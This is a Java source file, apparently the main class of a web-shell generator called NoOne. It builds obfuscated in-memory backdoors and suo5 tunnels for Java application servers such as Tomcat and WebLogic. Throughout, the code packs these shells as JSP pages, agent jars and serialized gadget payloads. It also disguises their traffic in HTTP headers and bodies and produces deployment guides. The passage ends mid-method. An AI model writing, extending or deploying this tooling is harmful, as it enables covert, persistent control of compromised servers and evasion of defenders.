package com.noone.javagen;

import com.google.gson.Gson;
import com.google.gson.GsonBuilder;
import com.google.gson.JsonSyntaxException;
import com.noone.javagen.decompile.CfrDecompiler;
import com.reajason.javaweb.memshell.MemShellGenerator;
import com.reajason.javaweb.memshell.MemShellResult;
import com.reajason.javaweb.memshell.PackerRegistry;
import com.reajason.javaweb.memshell.ShellType;
import com.reajason.javaweb.memshell.config.InjectorConfig;
import com.reajason.javaweb.memshell.config.ObfuscationConfig;
import com.reajason.javaweb.memshell.config.ObfuscationScope;
import com.reajason.javaweb.memshell.config.ShellConfig;
import com.reajason.javaweb.memshell.generator.InjectorGenerator;
import com.reajason.javaweb.memshell.obfuscation.ClassObfuscation;
import com.reajason.javaweb.memshell.obfuscation.MethodContracts;
import com.reajason.javaweb.memshell.obfuscation.ObfuscationInfo;
import com.reajason.javaweb.memshell.obfuscation.ObfuscationTarget;
import com.reajason.javaweb.memshell.server.AbstractServer;
import com.reajason.javaweb.packer.JarPacker;
import com.reajason.javaweb.packer.Packer;
import com.reajason.javaweb.packer.PackerCategory;
import com.reajason.javaweb.packer.Packers;
import com.reajason.javaweb.probe.ProbeContent;
import com.reajason.javaweb.probe.ProbeMethod;
import com.reajason.javaweb.probe.config.ProbeConfig;
import com.reajason.javaweb.probe.generator.response.ResponseGenerator;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.util.Base64;
import java.util.ArrayList;
import java.util.Collections;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Locale;
import java.util.regex.Pattern;

public class Main {

    private static final String SCHEMA_VERSION = "noone.javagen.v1";
    private static final String CONNECTOR_RESOURCE = "/META-INF/noone/NoOneConnector.class";
    private static final String CONNECTOR_SHA256_RESOURCE = "/META-INF/noone/connector.sha256";
    private static final String PROBE_METHOD_RESPONSE_BODY = "ResponseBody";
    private static final String PROBE_METHOD_RESPONSE_HEADER = "ResponseHeader";
    private static final Pattern PROBE_HEADER_NAME_PATTERN = Pattern.compile("[!#$%&'*+.^_`|~0-9A-Za-z-]+");
    private static final Gson GSON = new GsonBuilder().disableHtmlEscaping().create();

    private static void writeUtf8Line(java.io.PrintStream stream, String line) {
        byte[] bytes = (line + "\n").getBytes(StandardCharsets.UTF_8);
        stream.write(bytes, 0, bytes.length);
        stream.flush();
    }

    public static void main(String[] args) {
        // Disable external plugin directory scanning in memshell-party
        System.setProperty("memshell.plugins.dir", "/nonexistent-noone-disabled");
        if (args.length > 0 && "--list-packers".equals(args[0])) {
            try {
                writeUtf8Line(System.out, GSON.toJson(packerCatalog()));
            } catch (Throwable t) {
                String msg = t.getMessage() != null ? t.getMessage() : t.getClass().getSimpleName();
                fail(msg);
            }
            return;
        }
        if (args.length > 0 && "--list-servers".equals(args[0])) {
            try {
                writeUtf8Line(System.out, GSON.toJson(serverCatalog()));
            } catch (Throwable t) {
                String msg = t.getMessage() != null ? t.getMessage() : t.getClass().getSimpleName();
                fail(msg);
            }
            return;
        }
        if (args.length > 0 && "--compiler-info".equals(args[0])) {
            try {
                writeUtf8Line(System.out, GSON.toJson(SnippetCompiler.compilerInfo()));
            } catch (Throwable t) {
                String msg = t.getMessage() != null ? t.getMessage() : t.getClass().getSimpleName();
                fail(msg);
            }
            return;
        }
        if (args.length > 0 && ("compile".equals(args[0]) || "--compile".equals(args[0]))) {
            try {
                byte[] inputBytes = readAll(System.in, 24 * 1024 * 1024);
                String inputJson = new String(inputBytes, StandardCharsets.UTF_8).trim();
                if (inputJson.isEmpty()) {
                    writeUtf8Line(System.out, GSON.toJson(SnippetCompiler.CompileResponse.error("invalid_input", "empty stdin request")));
                    return;
                }
                SnippetCompiler.CompileRequest req = GSON.fromJson(inputJson, SnippetCompiler.CompileRequest.class);
                writeUtf8Line(System.out, GSON.toJson(SnippetCompiler.compile(req)));
            } catch (JsonSyntaxException t) {
                String msg = t.getMessage() != null ? t.getMessage() : "invalid compile JSON request";
                writeUtf8Line(System.out, GSON.toJson(SnippetCompiler.CompileResponse.error("invalid_input", msg)));
            } catch (Throwable t) {
                String msg = t.getMessage() != null ? t.getMessage() : t.getClass().getSimpleName();
                writeUtf8Line(System.out, GSON.toJson(SnippetCompiler.CompileResponse.error("compile_failed", msg)));
            }
            return;
        }
        if (args.length > 0 && ("decompile".equals(args[0]) || "--decompile".equals(args[0]))) {
            long started = System.nanoTime();
            try {
                byte[] inputBytes = readAll(System.in, 24 * 1024 * 1024);
                String inputJson = new String(inputBytes, StandardCharsets.UTF_8).trim();
                if (inputJson.isEmpty()) {
                    writeUtf8Line(System.out, GSON.toJson(CfrDecompiler.DecompileResponse.error("invalid_input", "", "empty stdin request", started)));
                    return;
                }
                CfrDecompiler.DecompileRequest req = GSON.fromJson(inputJson, CfrDecompiler.DecompileRequest.class);
                writeUtf8Line(System.out, GSON.toJson(CfrDecompiler.decompile(req)));
            } catch (Throwable t) {
                String msg = t.getMessage() != null ? t.getMessage() : t.getClass().getSimpleName();
                writeUtf8Line(System.out, GSON.toJson(CfrDecompiler.DecompileResponse.error("decompile_failed", "", msg, started)));
            }
            return;
        }
        try {
            byte[] inputBytes = readAll(System.in, 1024 * 1024);
            String inputJson = new String(inputBytes, StandardCharsets.UTF_8).trim();
            if (inputJson.isEmpty()) {
                fail("empty stdin request");
                return;
            }
            CliRequest req = GSON.fromJson(inputJson, CliRequest.class);
            CliResponse resp = generate(req);
            writeUtf8Line(System.out, GSON.toJson(resp));
        } catch (Throwable t) {
            String msg = t.getMessage() != null ? t.getMessage() : t.getClass().getSimpleName();
            fail(msg);
        }
    }

    public static CliResponse generate(CliRequest req) throws Exception {
        if (req == null) {
            throw new IllegalArgumentException("request must not be null");
        }
        if (!SCHEMA_VERSION.equals(req.schemaVersion)) {
            throw new IllegalArgumentException("unsupported schema_version: " + req.schemaVersion);
        }
        if (req.pskHex == null || !req.pskHex.matches("^[0-9a-fA-F]{64}$")) {
            throw new IllegalArgumentException("invalid psk_hex: must be 64 hex chars");
        }
        if ("suo5".equals(normalizeShellTool(req.shellTool))) {
            return generateSuo5(req);
        }
        validateCapabilityCombination(req);
        if (req.trafficProfile != null && (req.trafficProfile.hash == null || req.trafficProfile.hash.trim().isEmpty())) {
            throw new IllegalArgumentException("traffic_profile.hash is required");
        }
        if (req.trafficProfile != null) {
            validateTrafficProfile(req.trafficProfile, req.component, req.trafficMatch);
        }
        validateGenerationOptions(req);

        String packer = normalizePacker(req.packer);
        Packer packerImplementation = "class".equals(packer)
                ? null
                : PackerRegistry.getInstance().get(packer);

        byte[] connectorBytes = loadConnectorBytes();
        String connectorSha = sha256Hex(connectorBytes);
        String expectedConnectorSha = loadConnectorSha256();
        if (expectedConnectorSha == null || expectedConnectorSha.isEmpty()) {
            throw new IllegalStateException("missing embedded connector.sha256 resource");
        }
        if (!expectedConnectorSha.equalsIgnoreCase(connectorSha)) {
            throw new IllegalStateException("embedded NoOneConnector.class sha256 mismatch");
        }

        String server = mapServer(req.container);
        String componentType = mapComponentType(req.container, req.component);
        boolean jakarta = componentType.startsWith(ShellType.JAKARTA);
        int targetJdk = req.targetJdk <= 0 ? (jakarta ? 17 : 8) : req.targetJdk;
        int targetJreVersion = 44 + targetJdk;

        String urlPattern = normalizeUrlPattern(req.component, req.urlPattern);
        String customShellClassName = null;
        if (req.className != null && !req.className.trim().isEmpty()) {
            String trimmedClass = req.className.trim();
            if (!trimmedClass.matches("^[A-Za-z_$][A-Za-z0-9_$]*(\\.[A-Za-z_$][A-Za-z0-9_$]*)*$")) {
                throw new IllegalArgumentException("invalid class_name: must be a valid Java FQCN");
            }
            customShellClassName = trimmedClass;
        }
        String injectorClassName = null;
        if (packerImplementation != null && packerImplementation.requiresSpringExpressionPackage()) {
            injectorClassName = packerImplementation.generateSpringExpressionClassName();
        }
        String injectorHelperClassName = valueOrEmpty(req.injectorHelperClassName).trim();
        if (injectorHelperClassName.isEmpty()) injectorHelperClassName = null;

        boolean isStandalone = isStandaloneComponent(req.component);
        String trafficMode = isStandalone ? "none" : "header";
        String trafficName = isStandalone ? "" : "User-Agent";
        String trafficValue = "";
        String requestMethod = isRawWebSocketComponent(req.component) ? "GET" : "POST";
        String requestContentType = "";
        String requestCarrierType = "raw_body";
        String requestFieldName = "payload";
        String requestEncoding = "raw";
        if (req.trafficProfile != null && req.trafficProfile.request != null) {
            if (req.trafficProfile.request.method != null && !req.trafficProfile.request.method.trim().isEmpty()) {
                requestMethod = req.trafficProfile.request.method.trim().toUpperCase(Locale.ROOT);
            }
            if (req.trafficProfile.request.contentType != null) {
                requestContentType = req.trafficProfile.request.contentType.trim();
            }
            requestEncoding = req.trafficProfile.request.encoding == null ? "raw" : req.trafficProfile.request.encoding.trim();
            if (req.trafficProfile.request.carrier != null) {
                requestCarrierType = req.trafficProfile.request.carrier.type == null ? "raw_body" : req.trafficProfile.request.carrier.type.trim();
                if (req.trafficProfile.request.carrier.fieldName != null && !req.trafficProfile.request.carrier.fieldName.trim().isEmpty()) {
                    requestFieldName = req.trafficProfile.request.carrier.fieldName.trim();
                }
            }
            // The complete profile rule array is the source of truth. Legacy
            // TrafficMatch is used only when no profile was supplied.
        }
        boolean profileHasNonBodyRules = trafficProfileHasNonBodyMatch(req.trafficProfile);
        if (req.trafficMatch != null) {
            trafficMode = req.trafficMatch.mode == null ? "" : req.trafficMatch.mode.trim().toLowerCase(Locale.ROOT);
            trafficName = req.trafficMatch.name == null ? "" : req.trafficMatch.name.trim();
            trafficValue = req.trafficMatch.value == null ? "" : req.trafficMatch.value;
            validateTrafficMatch(req.component, trafficMode, trafficName);
        } else if (profileHasNonBodyRules) {
            trafficMode = "none";
            trafficName = "";
            trafficValue = "";
        } else if (!isStandalone) {
            throw new IllegalArgumentException("traffic_match is required for " + canonicalComponent(req.component));
        } else {
            trafficMode = "none";
            trafficName = "";
            trafficValue = "";
        }

        boolean shrink = req.shrink == null || req.shrink.booleanValue();
        boolean debug = req.debug != null && req.debug.booleanValue();
        boolean bypassJavaModule = req.byPassJavaModule != null && req.byPassJavaModule.booleanValue();
        boolean lambdaSuffix = req.lambdaSuffix != null && req.lambdaSuffix.booleanValue();
        String effectiveServerVersion = valueOrEmpty(req.serverVersion).trim();
        if ("jetty".equals(canonicalContainer(req.container))
                && (ShellType.HANDLER.equals(componentType) || ShellType.JAKARTA_HANDLER.equals(componentType))
                && effectiveServerVersion.isEmpty()) {
            effectiveServerVersion = "7+";
        }
        ShellConfig.ShellConfigBuilder shellBuilder = ShellConfig.builder()
                .server(server)
                .serverVersion(effectiveServerVersion)
                .shellTool("NoOne")
                .shellType(componentType)
                .targetJreVersion(targetJreVersion)
                .shrink(shrink)
                .debug(debug)
                .byPassJavaModule(bypassJavaModule)
                .lambdaSuffix(lambdaSuffix);
        ProbeConfig probeConfig = buildProbeConfig(req);
        if (probeConfig != null) {
            shellBuilder.probe(probeConfig);
        }
        if (req.obfuscation != null && req.obfuscation.enabled
                && (packerImplementation == null || !packerImplementation.transportedAsSpelExpression())) {
            Map<String, Object> obfuscationOptions = new java.util.LinkedHashMap<>();
            obfuscationOptions.put("methodBlackList", java.util.Arrays.asList(
                    "getConnector", "handleBootstrapFrame", "defineBootstrapClass",
                    "cfgPskHex", "cfgSiteBaseIdHex", "cfgBridgeGroupHex", "cfgRuntimeFlags",
                    "getComponentType", "getComponentName", "getShellComponent",
                    "getDelegateInvoker", "replaceDelegateInvoker",
                    "getOriginalService", "replaceOriginalService",
                    "restoreComponent", "deactivateComponent",
                    "bridgeInvoke", "getBridgeRecord", "onChildRestored"));
            obfuscationOptions.put("enableFieldName", Boolean.FALSE);
            obfuscationOptions.put("enableControlFlow", Boolean.FALSE);
            obfuscationOptions.put("enableTrim", Boolean.TRUE);
            shellBuilder.obfuscation(ObfuscationConfig.enabled(obfuscationOptions));
            shellBuilder.obfuscationScope(ObfuscationScope.valueOf(valueOrDefault(req.obfuscationScope, "ALL").toUpperCase(Locale.ROOT)));
        }
        ShellConfig config = shellBuilder.build();

        InjectorConfig.InjectorConfigBuilder injectorBuilder = InjectorConfig.builder()
                .urlPattern(urlPattern)
                .staticInitialize(req.staticInitialize != null && req.staticInitialize.booleanValue());
        if (customShellClassName != null) injectorBuilder.shellClassName(customShellClassName);
        if (injectorClassName != null) injectorBuilder.injectorClassName(injectorClassName);
        if (injectorHelperClassName != null) injectorBuilder.injectorHelperClassName(injectorHelperClassName);
        InjectorConfig injectorConfig = injectorBuilder.build();

        NoOneConnectorToolConfig toolConfig = new NoOneConnectorToolConfig();
        if (customShellClassName != null) {
            toolConfig.setShellClassName(customShellClassName);
        }
        toolConfig.setPskHex(req.pskHex.toLowerCase(Locale.ROOT));
        toolConfig.setSiteBaseIdHex(req.siteBaseIdHex == null ? "" : req.siteBaseIdHex.toLowerCase(Locale.ROOT));
        toolConfig.setTrafficMode(trafficMode);
        toolConfig.setTrafficName(trafficName);
        toolConfig.setTrafficValue(trafficValue);
        toolConfig.setRequestMethod(requestMethod);
        toolConfig.setRequestContentType(requestContentType);
        toolConfig.setRequestCarrierType(requestCarrierType);
        toolConfig.setRequestFieldName(requestFieldName);
        toolConfig.setRequestEncoding(requestEncoding);
        if (req.trafficProfile != null && req.trafficProfile.request != null) {
            CliRequest.RequestSpec requestSpec = req.trafficProfile.request;
            toolConfig.setReqMatchRules(flattenRules(requestSpec.match));
            if (requestSpec.carrier != null) {
                String leftAnchor = valueOrEmpty(requestSpec.carrier.leftAnchor);
                String rightAnchor = valueOrEmpty(requestSpec.carrier.rightAnchor);
                String template = valueOrEmpty(requestSpec.carrier.template);
                int payload = template.indexOf("{{payload}}");
                if (payload >= 0 && leftAnchor.length() == 0 && rightAnchor.length() == 0) {
                    String leftTemplate = template.substring(0, payload);
                    String rightTemplate = template.substring(payload + 11);
                    int leftMarker = leftTemplate.lastIndexOf("}}");
                    int rightMarker = rightTemplate.indexOf("{{");
                    leftAnchor = leftMarker >= 0 ? leftTemplate.substring(leftMarker + 2) : leftTemplate;
                    rightAnchor = rightMarker >= 0 ? rightTemplate.substring(0, rightMarker) : rightTemplate;
                }
                toolConfig.setRequestLeftAnchor(leftAnchor);
                toolConfig.setRequestRightAnchor(rightAnchor);
                toolConfig.setReqFileName(valueOrEmpty(requestSpec.carrier.fileName));
                toolConfig.setReqPartContentType(valueOrEmpty(requestSpec.carrier.partContentType));
                toolConfig.setReqExtraFields(flattenMap(requestSpec.carrier.extraFields));
            }
            toolConfig.setReqHeaders(flattenMap(requestSpec.headers));
            toolConfig.setReqQueryParams(flattenMap(requestSpec.queryParams));
            toolConfig.setReqCookies(flattenMap(requestSpec.cookies));
            toolConfig.setMaxEncodedBodyBytes(maxEncodedRequestBytes(requestSpec));
        }
        if (req.trafficProfile != null && req.trafficProfile.response != null) {
            CliRequest.ResponseSpec responseSpec = req.trafficProfile.response;
            toolConfig.setRespStatus(responseSpec.statusCode <= 0 ? 200 : responseSpec.statusCode);
            toolConfig.setRespContentType(valueOrDefault(responseSpec.contentType, "application/octet-stream"));
            toolConfig.setRespHeaders(flattenHeaders(responseSpec.headers));
            toolConfig.setRespHasCacheControl(hasHeader(responseSpec.headers, "Cache-Control"));
            if (responseSpec.carrier != null) {
                toolConfig.setRespCarrierType(valueOrDefault(responseSpec.carrier.type, "raw_body"));
                toolConfig.setRespCarrierField(valueOrEmpty(responseSpec.carrier.fieldName));
                String template = valueOrEmpty(responseSpec.carrier.template);
                int payload = template.indexOf("{{payload}}");
                if (payload >= 0) {
                    toolConfig.setRespTemplatePrefix(template.substring(0, payload));
                    toolConfig.setRespTemplateSuffix(template.substring(payload + 11));
                }
                toolConfig.setRespTemplate(template);
                toolConfig.setRespLeftAnchor(valueOrEmpty(responseSpec.carrier.leftAnchor));
                toolConfig.setRespRightAnchor(valueOrEmpty(responseSpec.carrier.rightAnchor));
                toolConfig.setRespFileName(valueOrEmpty(responseSpec.carrier.fileName));
                toolConfig.setRespPartContentType(valueOrEmpty(responseSpec.carrier.partContentType));
                toolConfig.setRespExtraFields(flattenMap(responseSpec.carrier.extraFields));
            }
            toolConfig.setRespEncoding(valueOrDefault(responseSpec.encoding, "raw"));
            toolConfig.setFallbackStatus(responseSpec.fallbackStatus <= 0 ? 200 : responseSpec.fallbackStatus);
            toolConfig.setFallbackContentType(valueOrDefault(responseSpec.fallbackContentType,
                    valueOrDefault(responseSpec.contentType, "application/json")));
            toolConfig.setFallbackBody(valueOrDefault(responseSpec.fallbackBody, "{\"status\":\"ok\"}"));
        }
        MemShellResult result = generateConnector(config, injectorConfig, toolConfig);
        String serverLower = server.toLowerCase(Locale.ROOT);
        boolean isRawWebSocket = ShellType.RAW_WEBSOCKET.equals(componentType)
                || ShellType.JAKARTA_RAW_WEBSOCKET.equals(componentType);
        if ("websphere".equals(serverLower)
                && req.serverVersion != null && req.serverVersion.toLowerCase(Locale.ROOT).contains("liberty")
                && isRawWebSocket) {
            applyCustomRawWsHelper(result, LibertyRawWsHelper.class);
        } else if ("jetty".equals(serverLower) && isRawWebSocket) {
            applyCustomRawWsHelper(result, JettyRawWsHelper.class);
        }

        CliResponse resp = new CliResponse();
        resp.connectorSha256 = connectorSha;
        if (req.trafficProfile != null) {
            resp.trafficProfileId = valueOrEmpty(req.trafficProfile.id);
            resp.trafficProfileHash = valueOrEmpty(req.trafficProfile.hash);
        }
        resp.probe = buildProbeResult(result);

        resp.artifacts.add(buildArtifact(result, packer));

        resp.deployGuide = buildDeployGuide(req, componentType, targetJdk, packer, urlPattern, trafficMode, trafficName, trafficValue, result);
        resp.rollbackGuide = buildRollbackGuide(req, componentType, packer, result);
        return resp;
    }

    private static void applyCustomRawWsHelper(MemShellResult result, Class<?> helperTemplateClass) throws Exception {
        ShellConfig shellConfig = result.getShellConfig();
        InjectorConfig injectorConfig = result.getInjectorConfig();
        ProbeConfig probeConfig = shellConfig.getProbe();
        boolean probeEnabled = probeConfig != null;
        String injectorClassName = injectorConfig.getInjectorClassName();
        if (probeEnabled) {
            String wrapperSuffix = "Wrapper";
            if (injectorClassName == null || !injectorClassName.endsWith(wrapperSuffix)) {
                throw new IllegalStateException("probe wrapper injector class name is missing Wrapper suffix");
            }
            injectorClassName = injectorClassName.substring(0, injectorClassName.length() - wrapperSuffix.length());
        }
        String helperClassName = result.getShellClassName() + "$RawWsHelper";
        byte[] helperBytes = LibertyRawWsHelperGenerator.getBytes(helperTemplateClass, helperClassName, shellConfig);
        boolean obfuscationEnabled = shellConfig.isObfuscationEnabled();
        ObfuscationScope scope = shellConfig.getObfuscationScope();
        if (obfuscationEnabled && scope.includesMemshell() && scope.includesHelperAndWrapper()) {
            Map<String, byte[]> helperRelatedClasses = Collections.singletonMap("shell", result.getShellBytes());
            helperBytes = ClassObfuscation.obfuscate(
                    helperBytes, helperClassName, shellConfig.getTargetJreVersion(),
                    ObfuscationTarget.HELPER, shellConfig.getObfuscation(),
                    MethodContracts.RAW_WEBSOCKET_HELPER_CONTRACTS, helperRelatedClasses, true);
        }
        injectorConfig.setHelperClassBytes(helperBytes);
        injectorConfig.setInjectorClassName(injectorClassName);
        InjectorGenerator injectorGenerator = new InjectorGenerator(shellConfig, injectorConfig);
        byte[] injectorBytes = injectorGenerator.generate();
        Map<String, byte[]> innerClassBytes = injectorGenerator.getInnerClassBytes();
        if (obfuscationEnabled && scope.includesInjector()) {
            AbstractServer server = new MemShellGenerator().getServer(shellConfig.getServer());
            ObfuscationInfo obfuscationInfo = result.getObfuscationInfo();
            if (obfuscationInfo != null) {
                obfuscationInfo.setOriginalInjectorSize(injectorBytes.length);
            }
            byte[] originalInjectorBytes = injectorBytes;
            Map<String, byte[]> originalInnerClassBytes = new LinkedHashMap<>(innerClassBytes);
            Map<String, byte[]> relatedClasses = new LinkedHashMap<>(originalInnerClassBytes);
            relatedClasses.put("helper", helperBytes);
            injectorBytes = ClassObfuscation.obfuscate(
                    injectorBytes, injectorClassName, shellConfig.getTargetJreVersion(),
                    ObfuscationTarget.INJECTOR, shellConfig.getObfuscation(),
                    server.getInjectorMethodContracts(shellConfig.getShellType()), relatedClasses, probeEnabled);
            if (obfuscationInfo != null) {
                obfuscationInfo.setObfuscatedInjectorSize(injectorBytes.length);
            }
            Map<String, byte[]> obfuscatedInnerClassBytes = new LinkedHashMap<>();
            for (Map.Entry<String, byte[]> entry : originalInnerClassBytes.entrySet()) {
                Map<String, byte[]> companionRelatedClasses = new LinkedHashMap<>(originalInnerClassBytes);
                companionRelatedClasses.remove(entry.getKey());
                companionRelatedClasses.put("injector", originalInjectorBytes);
                companionRelatedClasses.put("helper", helperBytes);
                byte[] companionBytes = ClassObfuscation.obfuscate(
                        entry.getValue(), entry.getKey(), shellConfig.getTargetJreVersion(),
                        ObfuscationTarget.INJECTOR, shellConfig.getObfuscation(),
                        MethodContracts.CONSERVATIVE, companionRelatedClasses, false);
                obfuscatedInnerClassBytes.put(entry.getKey(), companionBytes);
            }
            innerClassBytes = obfuscatedInnerClassBytes;
        }
        if (probeEnabled) {
            injectorBytes = ResponseGenerator.wrapBytecode(
                    probeConfig, shellConfig.getServer(), injectorClassName + "Wrapper", injectorBytes);
            injectorConfig.setInjectorClassName(probeConfig.getShellClassName());
            if (obfuscationEnabled && scope.includesHelperAndWrapper()) {
                injectorBytes = ClassObfuscation.obfuscate(
                        injectorBytes, injectorConfig.getInjectorClassName(), shellConfig.getTargetJreVersion(),
                        ObfuscationTarget.PROBE, shellConfig.getObfuscation(),
                        MethodContracts.PROBE_COMMON, Collections.<String, byte[]>emptyMap(), false);
            }
        }
        result.setHelperClassName(helperClassName);
        result.setHelperBytes(helperBytes);
        result.setHelperSize(helperBytes.length);
        result.setHelperBytesBase64Str(Base64.getEncoder().encodeToString(helperBytes));
        result.setInjectorClassName(injectorConfig.getInjectorClassName());
        if (shellConfig.isShrink()) {
            injectorBytes = ClassSignatureStripper.strip(injectorBytes);
        }
        result.setInjectorBytes(injectorBytes);
        result.setInjectorInnerClassBytes(innerClassBytes);
        result.setInjectorSize(injectorBytes.length);
        result.setInjectorBytesBase64Str(Base64.getEncoder().encodeToString(injectorBytes));
    }

    public static PackerCatalogResponse packerCatalog() {
        PackerRegistry registry = PackerRegistry.getInstance();
        PackerCatalogResponse response = new PackerCatalogResponse();
        for (PackerCategory category : registry.getTree()) {
            List<String> children = category.getChildren() == null
                    ? Collections.<String>emptyList()
                    : category.getChildren();
            response.packers.add(new PackerCategoryEntry(category.getName(), children));
        }
        return response;
    }

    public static ServerCatalogResponse serverCatalog() {
        com.noone.javagen.injector.ExtendedServers.ensureRegistered();
        MemShellGenerator generator = new MemShellGenerator();
        Map<String, Map<String, List<String>>> catalog = generator.getShellTypeCatalog().asMap();
        ServerCatalogResponse response = new ServerCatalogResponse();
        for (String serverName : generator.getSupportedServers()) {
            com.reajason.javaweb.memshell.server.AbstractServer server = generator.getServer(serverName);
            if (server == null) {
                continue;
            }
            Map<String, List<String>> tools = catalog.get(serverName);
            List<String> shellTypes = tools == null ? Collections.<String>emptyList() : tools.get("NoOne");
            List<String> suo5ShellTypes = tools == null ? Collections.<String>emptyList() : tools.get("Suo5");
            if (shellTypes == null || shellTypes.isEmpty()) {
                continue;
            }
            ServerCatalogEntry entry = new ServerCatalogEntry(
                    serverName,
                    server.getMinimumTargetJreVersion(),
                    shellTypes);
            if (suo5ShellTypes != null) entry.suo5ShellTypes.addAll(suo5ShellTypes);
            response.servers.add(entry);
        }
        return response;
    }

    private static String normalizePacker(String value) {
        String packer = valueOrEmpty(value).trim();
        if (packer.isEmpty()) {
            return Packers.DefaultBase64;
        }
        switch (packer.toLowerCase(Locale.ROOT)) {
            case "jsp":
                return Packers.ClassLoaderJSP;
            case "base64":
                return Packers.DefaultBase64;
            case "class":
                return "class";
            default:
                return packer;
        }
    }

    private static CliResponse.Artifact buildArtifact(MemShellResult result,
                                                      String packer) throws Exception {
        if ("class".equals(packer)) {
            byte[] injectorBytes = result.getInjectorBytes();
            return artifact(
                    simpleName(result.getInjectorClassName()) + ".class",
                    "application/java-vm",
                    "base64",
                    Base64.getEncoder().encodeToString(injectorBytes),
                    injectorBytes);
        }

        Packer implementation = PackerRegistry.getInstance().get(packer);
        String payload = PackerRegistry.getInstance().pack(packer, result);
        PackerKind kind = classifyPacker(packer, implementation);
        String base = artifactBaseName(result.getShellClassName());
        switch (kind) {
            case JSP:
                return textArtifact(base + ".jsp", payload);
            case JSPX:
                return textArtifact(base + ".jspx", payload);
            case BASE64:
                return textArtifact(base + ".b64.txt", payload);
            case TEXT:
                return textArtifact(base + ".txt", payload);
            case FILELESS:
                return binaryArtifact(base + "Agent.class", "application/java-vm", payload);
            case JAR:
                return binaryArtifact(base + "Payload.jar", "application/java-archive", payload);
            case AGENT:
                return binaryArtifact(base + "Agent.jar", "application/java-archive", payload);
            case SERIALIZED:
                return binaryArtifact(base + ".serialized.bin", "application/octet-stream", payload);
            default:
                throw new IllegalStateException("unsupported artifact kind: " + kind);
        }
    }

    private static PackerKind classifyPacker(String packer, Packer implementation) {
        if (Packers.FilelessAgent.equals(packer)) {
            return PackerKind.FILELESS;
        }
        if (packer.contains("JSP")) {
            return packer.contains("JSPX") ? PackerKind.JSPX : PackerKind.JSP;
        }
        if (Packers.DefaultBase64.equals(packer)
                || Packers.Base64URLEncoded.equals(packer)
                || Packers.GzipBase64.equals(packer)) {
            return PackerKind.BASE64;
        }
        if (packer.contains("JavaCommons") || packer.contains("Hessian")) {
            return PackerKind.SERIALIZED;
        }
        if (implementation instanceof JarPacker) {
            return packer.startsWith("Agent") ? PackerKind.AGENT : PackerKind.JAR;
        }
        return PackerKind.TEXT;
    }

    private static CliResponse.Artifact textArtifact(String filename, String content) throws Exception {
        byte[] raw = content.getBytes(StandardCharsets.UTF_8);
        return artifact(filename, "text/plain; charset=utf-8", "utf8", content, raw);
    }

    private static CliResponse.Artifact binaryArtifact(String filename, String contentType, String content)
            throws Exception {
        byte[] raw = Base64.getMimeDecoder().decode(content);
        return artifact(filename, contentType, "base64", content, raw);
    }

    private static CliResponse.Artifact artifact(String filename, String contentType, String encoding,
                                                 String content, byte[] raw) throws Exception {
        CliResponse.Artifact art = new CliResponse.Artifact();
        art.filename = filename;
        art.contentType = contentType;
        art.encoding = encoding;
        art.content = content;
        art.sha256 = sha256Hex(raw);
        return art;
    }

    private enum PackerKind {
        JSP, JSPX, BASE64, TEXT, FILELESS, JAR, AGENT, SERIALIZED
    }

    public static class PackerCatalogResponse {
        @com.google.gson.annotations.SerializedName("schema_version")
        public String schemaVersion = SCHEMA_VERSION;

        public List<PackerCategoryEntry> packers = new ArrayList<>();
    }

    public static class PackerCategoryEntry {
        public String name;
        public List<String> children;

        PackerCategoryEntry(String name, List<String> children) {
            this.name = name;
            this.children = children;
        }
    }

    public static class ServerCatalogResponse {
        @com.google.gson.annotations.SerializedName("schema_version")
        public String schemaVersion = SCHEMA_VERSION;

        public List<ServerCatalogEntry> servers = new ArrayList<>();
    }

    public static class ServerCatalogEntry {
        public String name;

        @com.google.gson.annotations.SerializedName("minimum_target_jre_version")
        public int minimumTargetJreVersion;

        @com.google.gson.annotations.SerializedName("shell_types")
        public List<String> shellTypes = new ArrayList<>();

        @com.google.gson.annotations.SerializedName("suo5_shell_types")
        public List<String> suo5ShellTypes = new ArrayList<>();

        ServerCatalogEntry(String name, int minimumTargetJreVersion, List<String> shellTypes) {
            this.name = name;
            this.minimumTargetJreVersion = minimumTargetJreVersion;
            if (shellTypes != null) {
                this.shellTypes.addAll(shellTypes);
            }
        }
    }

    private static String normalizeShellTool(String value) {
        String tool = valueOrEmpty(value).trim();
        if (tool.isEmpty() || "noone".equalsIgnoreCase(tool)) return "noone";
        if ("suo5".equalsIgnoreCase(tool)) return "suo5";
        throw new IllegalArgumentException("unsupported shell_tool: " + value);
    }

    private static void validateSuo5Options(CliRequest req) {
        if (!("tomcat".equals(canonicalContainer(req.container)) || "spring_mvc".equals(canonicalContainer(req.container))
                || "spring_webflux".equals(canonicalContainer(req.container)) || "jetty".equals(canonicalContainer(req.container))
                || "jetty5".equals(canonicalContainer(req.container)) || "undertow".equals(canonicalContainer(req.container))
                || "jboss".equals(canonicalContainer(req.container)) || "resin".equals(canonicalContainer(req.container))
                || "resin2".equals(canonicalContainer(req.container)) || "weblogic".equals(canonicalContainer(req.container))
                || "websphere".equals(canonicalContainer(req.container)) || "glassfish".equals(canonicalContainer(req.container))
                || "tongweb".equals(canonicalContainer(req.container)) || "bes".equals(canonicalContainer(req.container))
                || "inforsuite".equals(canonicalContainer(req.container)) || "apusic".equals(canonicalContainer(req.container))
                || "xxljob".equals(canonicalContainer(req.container)))) {
            throw new IllegalArgumentException("unsupported_combination container=" + canonicalContainer(req.container));
        }
        String packer = normalizePacker(req.packer);
        if (!packer.matches("^[A-Za-z0-9]+$")) {
            throw new IllegalArgumentException("unsupported_combination packer=" + valueOrEmpty(req.packer));
        }
        if (req.targetJdk != 0 && req.targetJdk != 6 && req.targetJdk != 8
                && req.targetJdk != 11 && req.targetJdk != 17 && req.targetJdk != 21
                && req.targetJdk != 25) {
            throw new IllegalArgumentException("unsupported_combination target_jdk=" + req.targetJdk);
        }
        String headerName = valueOrEmpty(req.suo5HeaderName).trim();
        if (!headerName.isEmpty()) {
            if (headerName.length() > 128) throw new IllegalArgumentException("invalid suo5_header_name: too long");
            if (!headerName.matches("^[!#$%&'*+.^_`|~0-9A-Za-z-]+$")) {
                throw new IllegalArgumentException("invalid suo5_header_name: must be an HTTP header token");
            }
        }
        String headerValue = valueOrEmpty(req.suo5HeaderValue);
        if (headerValue.indexOf('\r') >= 0 || headerValue.indexOf('\n') >= 0) {
            throw new IllegalArgumentException("invalid suo5_header_value: must not contain CR/LF");
        }
